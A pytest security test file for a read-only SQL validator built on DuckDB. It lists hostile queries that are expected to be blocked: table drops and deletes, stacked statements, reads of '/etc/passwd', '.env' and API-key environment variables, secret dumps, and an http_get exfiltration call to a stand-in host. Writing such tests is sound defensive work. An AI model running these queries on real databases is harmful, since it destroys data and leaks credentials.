"""Comprehensive SQLGlot AST security, injection prevention, and timeout tests."""

from __future__ import annotations

from pathlib import Path

import duckdb
import pytest

from qryvix.db import execute_readonly_sql, get_table_schema
from qryvix.sql_security import validate_sql

pytestmark = pytest.mark.security


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM v_monthly_kpis",
        "select month, revenue from v_monthly_kpis order by month;",
        "WITH monthly AS (SELECT month, revenue FROM v_monthly_kpis) SELECT * FROM monthly",
        "SELECT 'a' AS col UNION ALL SELECT 'b' AS col",
        "SELECT REPLACE(region, '-', ' ') AS clean_region FROM region_map",
        "SELECT o.order_id, c.customer_state FROM orders o JOIN customers c ON o.customer_id = c.customer_id",
        "SELECT COUNT(*) AS cnt FROM orders WHERE order_status = 'delivered'",
        "SELECT 'DROP TABLE orders' AS harmless_text FROM region_map",
    ],
)
def test_valid_readonly_queries_pass(sql: str) -> None:
    res = validate_sql(sql, default_limit=100, max_rows=500)
    assert res.is_valid is True, f"Expected valid query, got {res.error_code}: {res.error_message}"
    assert res.sanitized_sql is not None
    assert res.limit_applied is not None
    assert res.limit_applied <= 500


@pytest.mark.parametrize(
    "malicious_sql",
    [
        "",
        "   ",
        "DROP TABLE orders",
        "drop\ntable orders",
        "DELETE FROM orders WHERE order_status = 'canceled'",
        "DELETE\tFROM orders",
        "INSERT INTO orders VALUES ('x','y','z',NULL,NULL,NULL,NULL)",
        "UPDATE orders SET order_status = 'delivered'",
        "CREATE TABLE pwn AS SELECT 1",
        "ALTER TABLE orders ADD COLUMN evil INT",
        "TRUNCATE TABLE orders",
        "COPY orders TO '/tmp/leak.csv'",
        "ATTACH '/tmp/other.db' AS other",
        "DETACH other",
        "PRAGMA version",
        "INSTALL httpfs",
        "LOAD httpfs",
        "SET enable_external_access = true",
        "RESET ALL",
        "CALL pragma_version()",
        "SHOW ALL TABLES",
        "DESCRIBE orders",
        "EXPORT DATABASE '/tmp/dump'",
        "SELECT * FROM orders; DROP TABLE orders;",
        "SELECT * FROM orders; SELECT * FROM customers",
        "/* comment */ DROP TABLE orders",
        "SELECT * FROM read_csv_auto('data/csv/order_reviews.csv')",
        "SELECT * FROM read_csv('/etc/passwd')",
        "SELECT * FROM read_parquet('secret.parquet')",
        "SELECT * FROM read_json_auto('secrets.json')",
        "SELECT * FROM read_text('.env')",
        "SELECT * FROM glob('*')",
        "SELECT getenv('GROQ_API_KEY')",
        "SELECT * FROM duckdb_secrets()",
        "SELECT * FROM duckdb_extensions()",
        "SELECT * FROM duckdb_settings()",
        "SELECT * FROM sqlite_scan('data/sql_database/sales.db', 'orders')",
        "SELECT * FROM http_get('https://evil.example/exfil')",
        "SELECT * FROM '/etc/passwd'",
        "SELECT * FROM 'data/csv/order_reviews.csv'",
        "SELECT * FROM secret_users",
        "SELECT * FROM information_schema.tables",
        "SELECT * FROM temp.orders",
        "SELECT * FROM orders\x00",
    ],
)
def test_malicious_or_unauthorized_queries_blocked(malicious_sql: str) -> None:
    res = validate_sql(malicious_sql, default_limit=100, max_rows=500)
    assert res.is_valid is False, f"SECURITY FAILURE: query was NOT blocked: {malicious_sql!r}"
    assert res.error_code is not None


def test_limit_injection_and_capping() -> None:
    no_limit = validate_sql("SELECT * FROM orders", default_limit=50, max_rows=200)
    assert no_limit.is_valid is True
    assert no_limit.limit_applied == 50
    assert no_limit.was_limit_modified is True
    assert no_limit.sanitized_sql is not None and "LIMIT 50" in no_limit.sanitized_sql.upper()

    # String containing 'LIMIT' must NOT trick validator
    fake_limit = validate_sql("SELECT 'LIMIT' AS lbl FROM orders", default_limit=25, max_rows=200)
    assert fake_limit.is_valid is True
    assert fake_limit.limit_applied == 25
    assert fake_limit.was_limit_modified is True

    # Oversized LIMIT must be capped to max_rows
    huge = validate_sql("SELECT * FROM orders LIMIT 999999", default_limit=50, max_rows=200)
    assert huge.is_valid is True
    assert huge.limit_applied == 200
    assert huge.was_limit_modified is True
    assert huge.sanitized_sql is not None and "LIMIT 200" in huge.sanitized_sql.upper()


def test_oversized_query_length_blocked() -> None:
    res = validate_sql("SELECT 1 WHERE " + "1=1 AND " * 1200 + "1=1")
    assert res.is_valid is False
    assert res.error_code == "QUERY_TOO_LONG"


def test_get_schema_blocks_unauthorized_table(warehouse_path: Path) -> None:
    out = get_table_schema("orders; DROP TABLE customers", db_path=warehouse_path)
    assert out.startswith("BLOCKED:")
    out2 = get_table_schema("sqlite_master", db_path=warehouse_path)
    assert out2.startswith("BLOCKED:")


def test_duckdb_engine_blocks_external_access_defense_in_depth(warehouse_path: Path) -> None:
    conn = duckdb.connect(
        str(warehouse_path), read_only=True, config={"enable_external_access": False}
    )
    try:
        with pytest.raises(duckdb.PermissionException):
            conn.execute("SELECT * FROM read_csv_auto('data/csv/order_reviews.csv')").fetchall()
    finally:
        conn.close()


def test_query_timeout_interrupts_runaway_query(warehouse_path: Path) -> None:
    # Cartesian self-cross-join over orders (5804^3) triggers timeout safely
    slow_sql = (
        "SELECT COUNT(*) FROM orders a CROSS JOIN orders b CROSS JOIN orders c "
        "WHERE a.customer_id <> b.customer_id"
    )
    _, result = execute_readonly_sql(
        slow_sql,
        db_path=warehouse_path,
        timeout_seconds=0.35,
    )
    assert result.success is False
    assert result.error is not None
    assert "TIMEOUT" in result.error
